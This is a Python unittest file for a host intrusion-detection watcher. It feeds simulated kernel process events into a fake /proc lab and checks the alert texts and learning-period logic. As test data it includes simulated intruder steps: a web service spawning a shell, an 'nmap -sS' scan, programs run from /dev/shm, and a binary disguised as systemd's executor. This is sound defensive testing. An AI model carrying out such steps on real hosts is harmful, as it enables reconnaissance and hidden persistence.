#!/usr/bin/env python3
"""test_breakin.py - lab tests of roles/08-detection/files/auto-sec-breakin.

No root, no network, never the real Telegram, and no kernel: the program's
two kernel sources are fed with made-up bytes and tuples. Every test gets
its own lab root with a made-up /proc, the queue, the watcher's folder and
the "host's" files; the program runs with --root <lab>, so every path it
reads or writes is in there.

Every notice the program writes is read back with auto-sec-detect's own
parse_event(): what the watcher writes, the sender must be able to read.

Usage: python3 test_breakin.py [-v] [TestName ...]
Prints one PASS or FAIL line per test; exit 1 when one fails.
"""
import ast
import base64
import errno
import hashlib
import importlib.machinery
import importlib.util
import json
import os
import random
import shutil
import signal
import socket
import stat
import struct
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", "..", ".."))
PROGRAM = os.path.join(REPO, "roles", "08-detection", "files", "auto-sec-breakin")
DETECT = os.path.join(REPO, "roles", "08-detection", "files", "auto-sec-detect")
UNIT_FILE = os.path.join(REPO, "roles", "08-detection", "files", "auto-sec-breakin-watch.service")

sys.dont_write_bytecode = True      # the programs have no .py ending: no cache file next to them


def load_program(name, path):
    loader = importlib.machinery.SourceFileLoader(name, path)
    spec = importlib.util.spec_from_loader(name, loader)
    module = importlib.util.module_from_spec(spec)
    loader.exec_module(module)
    return module


mod = load_program("auto_sec_breakin", PROGRAM)
detect = load_program("auto_sec_detect", DETECT)
# 0.8.0's sender knows three more fields of a notice (tag, text, short) and takes a text of up to
# 3000 characters. While that part of auto-sec-detect is not in this tree yet, its reader is
# given the three names here, so that these tests still read every notice with the sender's own
# parse_event(). The format itself (v=1 first, end=1 last, NUL-ended fields, the size limits) is
# checked below without the sender's help.
SENDER_READY = all(key in detect.EVENT_KEYS for key in ("tag", "text", "short"))
if not SENDER_READY:
    detect.EVENT_KEYS = tuple(detect.EVENT_KEYS) + ("tag", "text", "short")

LD = "/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2"
T0 = 1795000000.0


def opened_file(name):
    """What the kernel's event says about a file that was opened to run it: (device, number, owner,
    mode). The tests name files that nobody made: a file that was opened is there, so it is made
    now, empty, in the lab. None for a file that cannot be there."""
    full = mod.ROOT + (name[:-10] if name.endswith(" (deleted)") else name)
    if not mod.ROOT or not name.startswith("/"):
        return None
    try:
        if not os.path.lexists(full):
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "wb"):
                pass
            os.chmod(full, 0o755)
        st = os.stat(full)
    except OSError:
        return None
    return (st.st_dev, st.st_ino, st.st_uid, st.st_mode)


def feed_as_the_kernel(self, ev, feed=mod.Tracker.feed):
    """The tests hand over ("open", pid, path); the kernel's own event also says which file that
    is. It is added here, for every open that does not carry it."""
    if ev[0] == "open" and len(ev) == 3:
        ev = ev + (opened_file(ev[2]),)
    return feed(self, ev)


mod.Tracker.feed = feed_as_the_kernel

SYSTEMCTL_STUB = """#!/bin/sh
# lab stub: answers from <lab>/stub/states ("<unit> <state>"; not listed = active)
d=$(dirname "$0")
case $1 in
  is-active)
    st=active
    while read -r u s; do [ "$u" = "$2" ] && st=$s; done < "$d/states"
    echo "$st"; [ "$st" = active ]; exit $? ;;
esac
exit 1
"""


class Clock:
    def __init__(self):
        self.t = T0

    def __call__(self):
        return self.t


def nl_msg(what, body):
    """One message of the process connector as the kernel sends it: struct nlmsghdr (16 bytes),
    struct cn_msg (20), struct proc_event (what, cpu, time: 16; then 24 bytes for the event)."""
    event = struct.pack("=IIQ", what, 1, 123456789) + body.ljust(24, b"\0")
    cn = struct.pack("=IIIIHH", 1, 1, 7, 0, len(event), 0) + event
    return struct.pack("=IHHII", 16 + len(cn), 3, 0, 7, 0) + cn


def fork_msg(ppid, pid, thread=False):
    return nl_msg(1, struct.pack("=iiii", ppid, ppid, pid + (1 if thread else 0), pid))


def exec_msg(pid, thread=False):
    return nl_msg(2, struct.pack("=ii", pid + (1 if thread else 0), pid))


def exit_msg(pid, thread=False):
    return nl_msg(0x80000000, struct.pack("=iiII", pid + (1 if thread else 0), pid, 0, 17))


def fan_rec(mask, fd, pid):
    """One struct fanotify_event_metadata: length, version 3, reserved, its own length, mask, descriptor, pid."""
    return struct.pack("=IBBHQii", 24, 3, 0, 24, mask, fd, pid)


class Lab:
    """One lab root: a made-up /proc, the queue, the watcher's folder, the settings, the host's files."""

    def __init__(self, conf="learning_days = 7\n"):
        self.root = tempfile.mkdtemp(prefix="breakin-lab.")
        for d in ("etc/auto-sec", "var/spool/auto-sec/events", "var/lib/auto-sec/breakin",
                  "var/lib/auto-sec/detect/logins", "stub", "run/auto-sec", "run/systemd/sessions", "proc/net",
                  "proc/sys/kernel/random", "proc/1", "tmp"):
            os.makedirs(os.path.join(self.root, d))
        self.queue = self.path("/var/spool/auto-sec/events")
        self.state = self.path("/var/lib/auto-sec/breakin")
        if conf is not None:
            self.write("/etc/auto-sec/breakin.conf", "# lab\n[breakin]\n" + conf)
        self.write("/stub/systemctl", SYSTEMCTL_STUB, 0o755)
        self.write("/stub/states", "")
        self.write("/proc/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt"
                                    "   uid  timeout inode\n")
        self.write("/proc/net/tcp6", "  sl  local_address                         remote_address"
                                     "                        st tx_queue rx_queue tr tm->when retrnsmt   uid"
                                     "  timeout inode\n")
        self.proc(1, cgroup="/init.scope", exe="/usr/lib/systemd/systemd", argv=["/sbin/init"], ppid=0)
        mod.ROOT = self.root
        detect.ROOT = self.root
        self.clock = Clock()
        self.taken = 0

    def close(self):
        mod.ROOT = ""
        detect.ROOT = ""
        shutil.rmtree(self.root, ignore_errors=True)

    def path(self, name):
        return self.root + name

    def write(self, name, text, mode=None, mtime=None):
        """Write a file of the lab. Every write gets a time of its own (long ago), so that a file
        that is written twice in the same moment still looks changed, as it would on a server."""
        full = self.path(name)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        if os.path.lexists(full):
            os.unlink(full)                    # (a new file in its place, as editors and package tools do it)
        with open(full, "wb") as fh:
            fh.write(text if isinstance(text, bytes) else text.encode())
        if mode is not None:
            os.chmod(full, mode)
        self.writes = getattr(self, "writes", 0) + 1
        when = mtime if mtime is not None else T0 - 5000000 + self.writes
        os.utime(full, (when, when))
        return full

    def session(self, n, leader, start, user="root", rhost="203.0.113.5", service="sshd", realtime=True, state="active"):
        """A login session as systemd-logind writes it down."""
        self.write("/run/systemd/sessions/%s" % n, (
            "# This is private data. Do not parse.\nUID=0\nUSER=%s\nACTIVE=1\nIS_DISPLAY=1\nSTATE=%s\nREMOTE=%d\n"
            "TYPE=tty\nORIGINAL_TYPE=tty\nCLASS=user\nSCOPE=session-%s.scope\nFIFO=/run/systemd/sessions/%s.ref\n"
            "SERVICE=%s\n%sLEADER=%d\nAUDIT=%s\n%sMONOTONIC=5000000\n"
            % (user, state, 1 if rhost else 0, n, n, service, ("REMOTE_HOST=%s\n" % rhost) if rhost else "", leader, n,
               ("REALTIME=%d\n" % (start * 1000000)) if realtime else "")), mtime=start)

    def marker(self, pid, kind, when, user="root"):
        """What the sender writes when it has decided a login: q = quiet, l = it sent an alert."""
        self.write("/var/lib/auto-sec/detect/logins/%d" % pid, "%s %d %s\n" % (kind, when, user), 0o600)

    def read(self, name):
        with open(self.path(name), "rb") as fh:
            return fh.read()

    def proc(self, pid, cgroup=None, exe=None, argv=None, ppid=None, fds=None, raw_cgroup=None, environ=None, cwd=None,
             flags=4194560, uids=None):
        """A process in the made-up /proc: its cgroup, its exe link, its command line, its parent, its
        descriptors, its environment, its working folder, the kernel's flags (0x40: forked, no exec yet),
        its four user numbers (the Uid line of its status file)."""
        d = self.path("/proc/%d" % pid)
        os.makedirs(d, exist_ok=True)
        if uids is not None:
            self.write("/proc/%d/status" % pid, "Name:\tlab\nUmask:\t0022\nState:\tS (sleeping)\nTgid:\t%d\nPPid:\t1\n"
                       "Uid:\t%s\nGid:\t0\t0\t0\t0\nFDSize:\t64\n" % (pid, "\t".join("%d" % n for n in uids)))
        if environ is not None:
            self.write("/proc/%d/environ" % pid, b"".join(e.encode() + b"\0" for e in environ))
        if cwd is not None:
            if os.path.lexists(d + "/cwd"):
                os.unlink(d + "/cwd")
            os.symlink(cwd, d + "/cwd")
        if cgroup is not None:
            self.write("/proc/%d/cgroup" % pid, "0::%s\n" % cgroup)
        if raw_cgroup is not None:
            self.write("/proc/%d/cgroup" % pid, raw_cgroup)
        if exe is not None:
            if os.path.lexists(d + "/exe"):
                os.unlink(d + "/exe")
            os.symlink(exe, d + "/exe")
        if argv is not None:
            self.write("/proc/%d/cmdline" % pid, b"\0".join(a.encode() for a in argv) + b"\0")
        if ppid is not None:
            self.write("/proc/%d/stat" % pid, "%d (lab (x) y) S %d %d %d 0 -1 %d 100 0 0 0 1 2 0 0 20 0 1 0\n"
                       % (pid, ppid, pid, pid, flags))
        for n, target in enumerate(fds or (), 3):
            os.makedirs(d + "/fd", exist_ok=True)
            os.symlink(target, d + "/fd/%d" % n)

    def gone(self, pid):
        shutil.rmtree(self.path("/proc/%d" % pid), ignore_errors=True)

    def mounts(self, *more, pid=1):
        """The mount table of a process's view (process 1: the host's), as the kernel writes it: a usual
        server's, and after it (mount point, type) for each of `more`."""
        lines = ["21 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw",
                 "22 21 0:21 / /proc rw,nosuid,nodev,noexec shared:2 - proc proc rw",
                 "23 21 0:22 / /dev/shm rw,nosuid,nodev shared:3 - tmpfs tmpfs rw",
                 "24 21 0:23 / /run rw,nosuid,nodev shared:4 - tmpfs tmpfs rw,mode=755",
                 "25 21 8:2 / /home rw,relatime shared:5 - ext4 /dev/sda2 rw",
                 "26 21 0:24 / /sys/fs/fuse/connections rw,nosuid shared:6 - fusectl fusectl rw"]
        for n, (point, kind) in enumerate(more):
            lines.append("%d 21 0:%d / %s rw,nosuid,nodev shared:%d - %s made-up rw,user_id=1000"
                         % (40 + n, 50 + n, point.replace(" ", "\\040"), 20 + n, kind))
        self.write("/proc/%d/mountinfo" % pid, "\n".join(lines) + "\n")

    def touched(self, run):
        """Run something, and return every path that was handed to the kernel meanwhile to look at
        a file, a link or a folder (lstat, stat, readlink, open, listdir, scandir)."""
        seen, real = [], {name: getattr(os, name) for name in ("lstat", "stat", "readlink", "open", "listdir", "scandir")}

        def spy(name):
            def call(path, *args, **kwargs):
                seen.append(path if isinstance(path, str) else "")
                return real[name](path, *args, **kwargs)
            return call

        for name in real:
            setattr(os, name, spy(name))
        try:
            run()
        finally:
            for name, call in real.items():
                setattr(os, name, call)
        return seen

    def listen(self, inode, port=8080):
        """One listening TCP socket in /proc/net/tcp."""
        with open(self.path("/proc/net/tcp"), "a") as fh:
            fh.write("   0: 00000000:%04X 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 %d"
                     " 1 0000000000000000 100 0 0 10 0\n" % (port, inode))

    def notices(self):
        """Take every notice out of the queue: read with the sender's own parse_event(), and
        checked against the format by hand."""
        out = []
        for name in sorted(os.listdir(self.queue)):
            full = os.path.join(self.queue, name)
            assert detect.EVENT_NAME.match(name), name
            assert name.startswith("n."), name
            assert stat.S_IMODE(os.stat(full).st_mode) == 0o600, name
            with open(full, "rb") as fh:
                data = fh.read()
            assert len(data) < 16384, len(data)
            assert data.startswith(b"v=1\0") and data.endswith(b"\0end=1\0"), data[:40]
            parts = data[:-1].split(b"\0")
            assert all(b"=" in p for p in parts), parts
            raw = dict(p.split(b"=", 1) for p in parts)
            # (0.9: a notice can also carry a hint for auto_sec's buttons, in these six fields and no other)
            hint = sorted(set(raw) & {b"act", b"unit", b"user", b"fp", b"ses", b"app"})
            assert sorted(set(raw) - set(hint)) == sorted([b"v", b"src", b"kind", b"tag", b"ts", b"short", b"text", b"end"]), sorted(raw)
            assert [k for k in (b"act", b"unit", b"user", b"fp", b"ses", b"app") if k in raw] == \
                [p.split(b"=", 1)[0] for p in parts[5:5 + len(hint)]], parts[:12]      # after ts, before short and text
            assert not hint or raw.get(b"act") in (b"stop_unit", b"lock_key", b"not_me"), raw
            assert all(v and all(32 < c < 127 for c in v) for k, v in raw.items() if k in hint), raw
            assert all(c == 10 or 32 <= c < 127 for c in raw[b"text"]), raw[b"text"]
            assert all(32 <= c < 127 for c in raw[b"short"]), raw[b"short"]
            assert 0 < len(raw[b"text"]) <= 3000 and 0 < len(raw[b"short"]) <= 160
            assert raw[b"text"].count(b"\n") < 60
            fields, complete, _mtime = detect.parse_event(full)
            assert complete and fields is not None, name
            assert (fields["src"], fields["kind"], fields["v"]) == ("notice", "breakin", "1"), fields
            assert fields["tag"] in ("exec", "place", "recon", "info", "cage"), fields
            assert fields["tag"] in detect.BREAKIN_HEAD, fields          # the sender knows the tag: it gets a first line
            assert fields["short"] == raw[b"short"].decode()
            if SENDER_READY:
                assert fields["text"] == raw[b"text"].decode()        # the sender takes the whole text
            else:
                fields["text"] = raw[b"text"].decode()                # 0.7.0's reader cuts every field at 1024
            assert fields["ts"].isdigit()
            out.append(fields)
            os.unlink(full)
        self.taken += len(out)
        return out

    def texts(self):
        return [n["text"] for n in self.notices()]


class Base(unittest.TestCase):
    conf = "learning_days = 7\n"

    def setUp(self):
        self.lab = Lab(self.conf)
        self.addCleanup(self.lab.close)


WEB = "/system.slice/web.service"


class WithWatcher(Base):
    """A watcher in the lab: the tests hand it the kernel's tuples and move its clock."""

    def setUp(self):
        super().setUp()
        self.w = self.watcher()
        self.first = self.lab.texts()          # the note of the very first start
        # the web app: a server program that holds a listening socket, started by systemd
        self.lab.listen(5555)
        self.lab.proc(100, cgroup=WEB, exe="/usr/bin/node", argv=["node", "/srv/app/server.js"], ppid=1,
                      fds=["/dev/null", "socket:[5555]"])

    def tearDown(self):
        # the watcher never stops for one odd event: it counts it. In a test that is a failure.
        self.assertEqual(self.w.count["errors"], 0)
        self.assertEqual(self.w.places.count["errors"], 0)

    def watcher(self):
        w = mod.Watcher(mod.load_conf(), now=self.lab.clock)
        w.start()
        return w

    def restart(self, stop=True):
        """A new watcher on the same folder: after a stop, or after a kill (stop=False)."""
        if stop:
            self.w.stop()
        self.assertEqual(self.w.count["errors"], 0)
        self.w = self.watcher()

    def tick(self, seconds=0):
        self.lab.clock.t += seconds
        self.w.tick()

    def ticks(self, seconds):
        for _ in range(seconds):
            self.tick(1)

    def arm(self):
        """Go to the end of the learning time."""
        self.lab.clock.t = T0 + 7 * 86400
        self.w.tick()
        texts = self.lab.texts()
        self.assertEqual(len(texts), 1)
        self.assertTrue(texts[0].startswith("Break-in alerts: the learning time is over (7 days)."), texts[0])

    def ran(self, pid, ppid, prog, argv=None, cgroup=WEB, opens=None, exe=None, alive=True):
        """One program start as the kernel reports it: the fork, the opens, the exec."""
        if alive:
            self.lab.proc(pid, cgroup=cgroup, exe=exe or prog, argv=argv or [prog], ppid=ppid)
        for ev in [("fork", ppid, pid)] + [("open", pid, name) for name in (opens or [prog, LD])] + [("exec", pid)]:
            self.w.feed(ev)

    def shell(self, pid, ppid=100, cgroup=WEB, command="id"):
        """The web app starts a command line."""
        self.ran(pid, ppid, "/usr/bin/dash", ["sh", "-c", command], cgroup=cgroup)

    def known(self):
        return json.loads(self.lab.read("/var/lib/auto-sec/breakin/known.json"))

    def everything_written(self):
        """Every byte the watcher wrote: its folder, the queue, what was taken out of the queue."""
        out = b""
        for folder in (self.lab.state, self.lab.queue):
            for name in sorted(os.listdir(folder)):
                with open(os.path.join(folder, name), "rb") as fh:
                    out += fh.read()
        return out


class TestLearning(WithWatcher):
    def test_the_first_start_says_it_once(self):
        """the very first start: one note with the end of the learning time; a later start says nothing"""
        until = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(T0 + 7 * 86400))
        self.assertEqual(self.first, [
            "Break-in alerts are on.\n"
            "Learning until %s: until then a message comes only for dangerous signs (a service runs a program "
            "from /tmp or from memory; a network service starts a command line or a download tool), for changes in "
            "the places intruders use to come back, and for a login that looks around.\n"
            "After that, also when a service starts a program it never started before." % until])
        self.assertEqual(self.known()["learn_from"], T0)
        self.assertEqual(self.known()["armed_at"], 0)
        self.ticks(70)
        self.restart()
        self.restart(stop=False)
        self.ticks(70)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.known()["learn_from"], T0)

    def test_the_note_is_an_info_notice(self):
        """the note is a notice of tag info, with a short line for the list of late messages"""
        lab = Lab()
        self.addCleanup(lab.close)
        w = mod.Watcher(mod.load_conf(), now=lab.clock)
        w.start()
        got = lab.notices()
        self.assertEqual([(n["tag"], n["ts"]) for n in got], [("info", "%d" % T0)])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(T0)) + " break-in alerts are on, learning until "
                         + time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(T0 + 7 * 86400)))
        self.assertEqual(w.count["errors"], 0)
        mod.ROOT = detect.ROOT = self.lab.root

    def test_learning_is_silent(self):
        """during the learning time a new pair is learned and nothing is said"""
        self.shell(200, command="id; uname -a")
        self.ran(201, 200, "/usr/bin/id", ["id"])
        self.ran(202, 200, "/usr/bin/uname", ["uname", "-a"])
        self.ran(210, 100, "/usr/bin/git", ["git", "rev-parse", "HEAD"])
        self.ran(300, 3, "/usr/bin/run-parts", ["run-parts", "/etc/cron.hourly"], cgroup="/system.slice/cron.service")
        self.ticks(130)
        got = self.lab.texts()
        # (the command line started by the web app is a dangerous sign: that one is said, see TestSignB)
        self.assertEqual(len(got), 1)
        self.assertIn("started a command line", got[0])
        units = self.known()["units"]
        self.assertEqual(sorted(units), ["cron.service", "web.service"])
        self.assertEqual(sorted(units["web.service"]), ["/usr/bin/dash", "/usr/bin/git", "/usr/bin/id", "/usr/bin/uname"])
        self.assertEqual(units["cron.service"], {"/usr/bin/run-parts": T0})
        self.assertEqual(self.w.judge.count["learned"], 4)

    def test_the_end_of_the_learning_time_is_said_once(self):
        """the learning time ends by itself after 7 days: one note with what was learned, once, also after a restart"""
        self.ran(210, 100, "/usr/bin/git")
        self.ran(211, 100, "/usr/bin/convert")
        self.ran(300, 3, "/usr/bin/run-parts", cgroup="/system.slice/cron.service")
        self.lab.clock.t = T0 + 7 * 86400 - 2
        self.w.tick()
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.known()["armed_at"], 0)
        self.tick(2)
        got = self.lab.notices()
        self.assertEqual([n["tag"] for n in got], ["info"])
        self.assertEqual(got[0]["text"],
                         "Break-in alerts: the learning time is over (7 days).\n"
                         "auto_sec now knows 3 programs of 2 services. From now on a message comes when a service starts "
                         "a program it never started before.")
        self.assertTrue(got[0]["short"].endswith(" break-in alerts: the learning time is over"))
        self.assertEqual(self.known()["armed_at"], T0 + 7 * 86400)
        self.ticks(5)
        self.restart()
        self.restart(stop=False)
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])

    def test_a_changed_learning_time(self):
        """a changed learning_days moves the end while still learning, and nothing after it"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nlearning_days = 2\n")
        self.restart()
        self.assertEqual(self.w.judge.learn_until(), T0 + 2 * 86400)
        self.lab.clock.t = T0 + 2 * 86400 + 1
        self.w.tick()
        self.assertIn("the learning time is over (2 days)", self.lab.texts()[0])
        armed = self.known()["armed_at"]
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nlearning_days = 30\n")
        self.restart()
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.known()["armed_at"], armed)
        self.ran(210, 100, "/usr/bin/git")              # armed stays armed: this is new
        self.ticks(20)
        self.assertIn("auto_sec learned for 2 days what this service starts", self.lab.texts()[0])


class TestArm(WithWatcher):
    conf = "learning_days = 7\ntest_mode = true\n"

    def program(self, *args):
        return subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root] + list(args),
                              capture_output=True, text=True, timeout=30)

    def test_arm_ends_the_learning_time_in_test_mode(self):
        """`arm` with test_mode = true: the watcher ends the learning time within a second, and says so"""
        r = self.program("arm")
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "the watcher was asked to end the learning time now\n", ""))
        self.tick(1)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertTrue(got[0].startswith("Break-in alerts: the learning time is over (ended early by a test)."), got[0])
        self.assertEqual(self.known()["armed_at"], T0 + 1)
        self.assertFalse(os.path.exists(self.lab.state + "/arm.request"))
        self.assertEqual(self.program("arm").returncode, 0)       # asked again: nothing more happens
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertFalse(os.path.exists(self.lab.state + "/arm.request"))
        self.ran(210, 100, "/usr/bin/git")
        self.ticks(20)
        self.assertIn("auto_sec learned for less than a day what this service starts", self.lab.texts()[0])

    def test_arm_is_refused_without_test_mode(self):
        """`arm` without test_mode: it says why not, exits 2, and a request file somebody wrote is not read"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nlearning_days = 7\n")
        r = self.program("arm")
        self.assertEqual(r.returncode, 2)
        self.assertIn("needs test_mode = true in /etc/auto-sec/breakin.conf", r.stdout)
        self.assertFalse(os.path.exists(self.lab.state + "/arm.request"))
        self.restart()
        self.lab.write("/var/lib/auto-sec/breakin/arm.request", '{"t": 1}')
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.known()["armed_at"], 0)
        os.unlink(self.lab.state + "/arm.request")


class TestNew(WithWatcher):
    def setUp(self):
        super().setUp()
        self.lab.proc(150, cgroup=WEB, exe="/usr/bin/dash", argv=["sh", "/srv/app/job.sh"], ppid=100)
        self.w.feed(("fork", 100, 150))
        self.w.feed(("open", 150, "/srv/app/job.sh"))
        self.w.feed(("open", 150, "/usr/bin/dash"))
        self.w.feed(("open", 150, LD))
        self.w.feed(("exec", 150))                         # the app runs its job script: a command line, said once
        self.ticks(2)
        self.assertEqual([t.split("\n")[:2] for t in self.lab.texts()],
                         [["The service web.service started a command line:", "- sh /srv/app/job.sh"]])
        self.arm()
        self.t = self.lab.clock.t

    def test_a_new_pair_is_one_bundle(self):
        """after the learning time: two new programs of one service come as one message, 20 s after the last one"""
        self.ran(201, 150, "/usr/bin/id", ["id", "-u"])
        self.tick(5)
        self.ran(202, 150, "/usr/bin/uname", ["uname", "-a"])
        self.ticks(19)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["tag"], "exec")
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service started programs it never started before:",
            "- id -u",
            "- uname -a",
            "started by: job.sh",
            "time: " + mod.both_times(self.t),
            "auto_sec learned for 7 days what this service starts. This is new.",
            "If this was not a deploy, an update or a change of yours, look at the server."])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(self.t)) + " new: web.service started id, uname")
        self.assertEqual(got[0]["ts"], "%d" % self.t)
        self.ticks(700)
        self.assertEqual(self.lab.notices(), [])

    def test_one_program_and_a_path_alone(self):
        """one new program: "a program"; a command line that cannot be read any more: the program's path alone"""
        self.ran(201, 150, "/usr/bin/id", alive=False)
        self.ticks(20)
        self.assertEqual(self.lab.texts()[0].split("\n")[:3], [
            "The service web.service started a program it never started before:", "- /usr/bin/id", "started by: job.sh"])

    def test_a_pair_is_never_said_twice(self):
        """a pair is said once: not again, not after a restart, not after a kill"""
        self.ran(201, 150, "/usr/bin/id")
        self.ticks(20)
        self.assertEqual(len(self.lab.notices()), 1)
        self.assertIn("/usr/bin/id", self.known()["units"]["web.service"])      # written at once, with the notice
        self.ran(202, 150, "/usr/bin/id")
        self.ticks(700)
        self.restart()
        self.ran(203, 150, "/usr/bin/id")
        self.ticks(700)
        self.restart(stop=False)
        self.ran(204, 150, "/usr/bin/id")
        self.ticks(700)
        self.assertEqual(self.lab.notices(), [])

    def test_what_systemd_starts_for_a_unit_is_judged_too(self):
        """a unit's own command (its parent is process 1) is new like every other program: "its parent is 1" proves nothing"""
        self.ran(400, 1, "/usr/sbin/logrotate", cgroup="/system.slice/logrotate.service")
        # systemd 255: systemd-executor first, in init.scope, then the unit's program, in the same process
        self.ran(401, 1, "/usr/lib/systemd/systemd-executor", cgroup="/init.scope")
        self.lab.proc(401, cgroup="/system.slice/fresh.service", exe="/usr/local/bin/fresh")
        for ev in (("open", 401, "/usr/local/bin/fresh"), ("open", 401, LD), ("exec", 401)):
            self.w.feed(ev)
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(sorted(t.split("\n")[0] for t in got), [
            "The service fresh.service started a program it never started before:",
            "The service logrotate.service started a program it never started before:"])
        self.assertTrue(all("started by: systemd" in t for t in got), got)
        self.assertIn("/usr/local/bin/fresh", self.known()["units"]["fresh.service"])
        # A process that was handed over to process 1 (its parent ended), or that makes its children look
        # like children of process 1 (CLONE_PARENT), or any process after the kernel dropped messages and the
        # tables were wiped: the kernel reports "forked by 1". It is still judged.
        self.w.feed(("overflow", "proc"))
        self.ran(402, 1, "/var/lib/fresh/.cache/helper", cgroup="/system.slice/fresh.service")
        self.ticks(700)                                    # (a unit's next "something new" waits 10 minutes)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service fresh.service started a program it never started before:",
                                                  "- /var/lib/fresh/.cache/helper"])

    def through_the_helper(self, pid, ppid, prog, argv, cgroup, helper="/usr/lib/systemd/systemd-executor", opens=None):
        """systemd 255 and later: the new process, already in the unit's group, first becomes systemd's own
        helper, and that becomes the program (the same process)."""
        self.ran(pid, ppid, helper, [helper, "--deserialize", "47", "--log-level", "info", "--log-target", "journal-or-kmsg"],
                 cgroup=cgroup, opens=opens)
        self.lab.proc(pid, cgroup=cgroup, exe=prog, argv=argv)
        for ev in (("open", pid, prog), ("open", pid, LD), ("exec", pid)):
            self.w.feed(ev)

    def test_systemds_own_helper_is_no_program_of_a_unit(self):
        """systemd 255 starts every program of a unit through systemd-executor: the helper is never the unit's program, what it starts is"""
        fresh = "/system.slice/fresh.service"
        self.through_the_helper(401, 1, "/usr/local/bin/fresh", ["/usr/local/bin/fresh", "--serve"], fresh)
        self.through_the_helper(402, 1, "/usr/local/bin/fresh-post", ["/usr/local/bin/fresh-post"], fresh,
                                helper="/lib/systemd/systemd-executor")
        self.ticks(20)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:4], ["The service fresh.service started programs it never started before:",
                                                         "- /usr/local/bin/fresh --serve", "- /usr/local/bin/fresh-post",
                                                         "started by: systemd"])
        self.assertTrue(got[0]["short"].endswith(" new: fresh.service started fresh, fresh-post"), got[0]["short"])
        self.assertEqual(sorted(self.known()["units"]["fresh.service"]), ["/usr/local/bin/fresh", "/usr/local/bin/fresh-post"])
        self.assertNotIn("executor", json.dumps(self.known()) + json.dumps(got))
        # a start through the helper that somebody made by hand: the program is judged as always
        self.ticks(700)
        self.through_the_helper(410, 150, "/usr/bin/nmap", ["nmap", "-sS", "198.51.100.7"], WEB)
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:3], ["The service web.service started a program it never started before:",
                                                  "- " + mod.show_ascii(["nmap", "-sS", "198.51.100.7"]), "started by: job.sh"])
        self.through_the_helper(420, 100, "/usr/bin/dash", ["sh", "-c", "id"], WEB)
        self.through_the_helper(421, 100, "/dev/shm/.x", ["/dev/shm/.x"], WEB)
        self.ticks(2)
        self.assertEqual(sorted(t.split("\n")[0] for t in self.lab.texts()), [
            "The service web.service ran a program from /dev/shm:", "The service web.service started a command line:"])
        # a file of one's own that a failed exec left behind right before the helper is still a program of the unit,
        # and so is a file that is only NAMED like the helper
        self.ticks(700)
        self.through_the_helper(430, 150, "/usr/bin/true", ["true"], WEB,
                                opens=["/var/www/up/evil", "/usr/lib/systemd/systemd-executor", LD])
        self.ran(431, 150, "/var/www/up/systemd-executor", ["systemd-executor", "--deserialize", "3"])
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        lines = got[0].split("\n")
        self.assertEqual(lines[0], "The service web.service started programs it never started before:")
        self.assertIn("(file: /var/www/up/evil)", lines[1])
        self.assertIn("/usr/bin/true", self.w.judge.known.units["web.service"])
        self.assertEqual([name for name in self.w.judge.known.units["web.service"] if "executor" in name], ["/var/www/up/systemd-executor"])
        self.assertEqual(mod.EXECUTOR, ("/usr/lib/systemd/systemd-executor", "/lib/systemd/systemd-executor"))
        # the helper is no starter's name either: what it starts, systemd starts
        self.ticks(700)
        self.ran(440, 1, "/usr/lib/systemd/systemd-executor", cgroup=fresh)       # (it stays the helper for a while,
        self.ran(441, 440, "/usr/local/bin/fresh-child", cgroup=fresh)            # and starts something meanwhile)
        self.ran(442, 150, "/usr/lib/systemd/systemd-executor")                   # the same, made by hand in the web app
        self.ran(443, 442, "/usr/local/bin/web-child")
        self.ticks(20)
        got = sorted(self.lab.texts())
        self.assertEqual([t.split("\n")[:3] for t in got], [
            ["The service fresh.service started a program it never started before:", "- /usr/local/bin/fresh-child", "started by: systemd"],
            ["The service web.service started a program it never started before:", "- /usr/local/bin/web-child",
             "time: " + mod.both_times(self.lab.clock.t - 20)]])

    def test_the_timing_of_a_bundle(self):
        """20 s after the last new program, at the latest 60 s after the first; then one follow-up after 10 minutes"""
        for n in range(4):                                 # a new program every 15 s: never 20 s of quiet
            self.ran(500 + n, 150, "/usr/bin/tool%d" % n)
            self.ticks(15 if n < 3 else 14)
        self.assertEqual(self.lab.clock.t, self.t + 59)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)                                       # 60 s after the first
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].count("\n- "), 4)
        sent = self.lab.clock.t
        # what comes in the next 10 minutes is collected into one follow-up
        self.tick(30)
